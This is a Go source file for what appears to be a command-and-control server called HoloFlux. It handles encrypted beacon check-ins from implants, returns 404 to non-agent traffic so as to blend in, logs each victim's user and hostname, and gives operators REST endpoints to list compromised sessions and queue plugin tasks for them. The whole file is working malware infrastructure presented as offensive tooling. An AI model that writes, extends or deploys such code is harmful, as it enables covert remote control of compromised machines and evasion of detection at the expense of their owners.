package server

import (
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net/http"
	"strings"
	"time"

	"holoflux/core"
)

// BeaconHandler processes incoming beacon checkins from implants.
// POST /api/beacon — receives encrypted heartbeat, returns encrypted task.
func (s *HoloFluxServer) BeaconHandler(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}

	body, err := io.ReadAll(r.Body)
	if err != nil {
		http.Error(w, "read body failed", http.StatusBadRequest)
		return
	}
	defer r.Body.Close()

	// Decrypt incoming heartbeat
	plaintext, err := core.Decrypt(body, s.psk)
	if err != nil {
		// Could be non-agent traffic — return 404 to blend in
		http.NotFound(w, r)
		return
	}

	var msg core.Message
	if err := json.Unmarshal(plaintext, &msg); err != nil {
		http.NotFound(w, r)
		return
	}

	// Parse heartbeat data
	hbBytes, _ := json.Marshal(msg.Data)
	var hb core.HeartbeatData
	if err := json.Unmarshal(hbBytes, &hb); err != nil {
		http.NotFound(w, r)
		return
	}

	// Get or create session
	session, isNew := s.sessions.GetOrCreate(msg.ID, hb.Sysinfo, "http")
	if isNew {
		log.Printf("[+] New agent: %s (%s/%s) %s@%s",
			msg.ID, hb.Sysinfo.OS, hb.Sysinfo.Arch,
			hb.Sysinfo.User, hb.Sysinfo.Hostname)
	}

	// Check for pending results in heartbeat
	if msg.Type == "result" {
		resultBytes, _ := json.Marshal(msg.Data)
		var result core.Result
		if err := json.Unmarshal(resultBytes, &result); err == nil {
			// Find task to complete — use message ID as task reference
			session.CompleteTask(msg.ID, result)
		}
	}

	// Build response — send next pending task if any
	resp := core.Message{
		ID:        "server",
		Type:      "noop",
		Timestamp: time.Now().Unix(),
	}

	if task := session.NextPendingTask(); task != nil {
		resp.Type = "task"
		resp.Data = core.TaskData{
			TaskID:  task.ID,
			Plugin:  task.Plugin,
			Args:    task.Args,
			Timeout: task.Timeout,
		}
		log.Printf("[>] Task %s → %s: %s %v", task.ID, session.ID(), task.Plugin, task.Args)
	}

	respJSON, _ := json.Marshal(resp)
	encrypted, err := core.Encrypt(respJSON, s.psk)
	if err != nil {
		http.Error(w, "encrypt failed", http.StatusInternalServerError)
		return
	}

	w.Header().Set("Content-Type", "application/octet-stream")
	w.Write(encrypted)
}

// ── REST API for operator ───────────────────────────────────────────────────

// GET /api/sessions — list all active sessions
func (s *HoloFluxServer) ListSessions(w http.ResponseWriter, r *http.Request) {
	type sessionInfo struct {
		ID        string       `json:"id"`
		OS        string       `json:"os"`
		Arch      string       `json:"arch"`
		User      string       `json:"user"`
		Hostname  string       `json:"hostname"`
		Transport string       `json:"transport"`
		LastSeen  string       `json:"last_seen"`
		Tasks     int          `json:"pending_tasks"`
	}

	var out []sessionInfo
	for _, sess := range s.sessions.List() {
		pending := 0
		for _, t := range sess.Tasks() {
			if t.Status == "pending" {
				pending++
			}
		}
		info := sess.AgentInfo()
		out = append(out, sessionInfo{
			ID:        sess.ID(),
			OS:        info.OS,
			Arch:      info.Arch,
			User:      info.User,
			Hostname:  info.Hostname,
			Transport: sess.TransportName(),
			LastSeen:  sess.LastSeen().Format(time.RFC3339),
			Tasks:     pending,
		})
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(out)
}

// POST /api/sessions/{id}/task — queue a task for an agent
// Body: {"plugin": "processes", "args": {}, "timeout": 30, "priority": 1}
func (s *HoloFluxServer) QueueTaskHandler(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}

	// Extract session ID from path: /api/sessions/{id}/task
	parts := strings.Split(strings.TrimPrefix(r.URL.Path, "/api/sessions/"), "/")
	if len(parts) < 2 || parts[1] != "task" {
		http.Error(w, "invalid path", http.StatusBadRequest)
		return
	}
	sessionID := parts[0]

	session, err := s.sessions.Get(sessionID)
	if err != nil {
		http.Error(w, err.Error(), http.StatusNotFound)
		return
	}

	var task Task
	if err := json.NewDecoder(r.Body).Decode(&task); err != nil {
		http.Error(w, "invalid json: "+err.Error(), http.StatusBadRequest)
		return
	}

	if task.Plugin == "" {
		http.Error(w, "plugin name required", http.StatusBadRequest)
		return
	}

	// Generate task ID
	task.ID = fmt.Sprintf("task_%d", time.Now().UnixNano())
	session.QueueTask(&task)

	log.Printf("[+] Task queued: %s → %s (%s)", task.ID, sessionID, task.Plugin)

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]string{
		"task_id":    task.ID,
		"session_id": sessionID,
		"status":     "pending",
	})
}

// GET /api/sessions/{id}/tasks — list tasks for a session
func (s *HoloFluxServer) ListTasksHandler(w http.ResponseWriter, r *http.Request) {
	parts := strings.Split(strings.TrimPrefix(r.URL.Path, "/api/sessions/"), "/")
	if len(parts) < 2 || parts[1] != "tasks" {
		http.Error(w, "invalid path", http.StatusBadRequest)
		return
	}
	sessionID := parts[0]

	session, err := s.sessions.Get(sessionID)
	if err != nil {
		http.Error(w, err.Error(), http.StatusNotFound)
		return
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(session.Tasks())
}
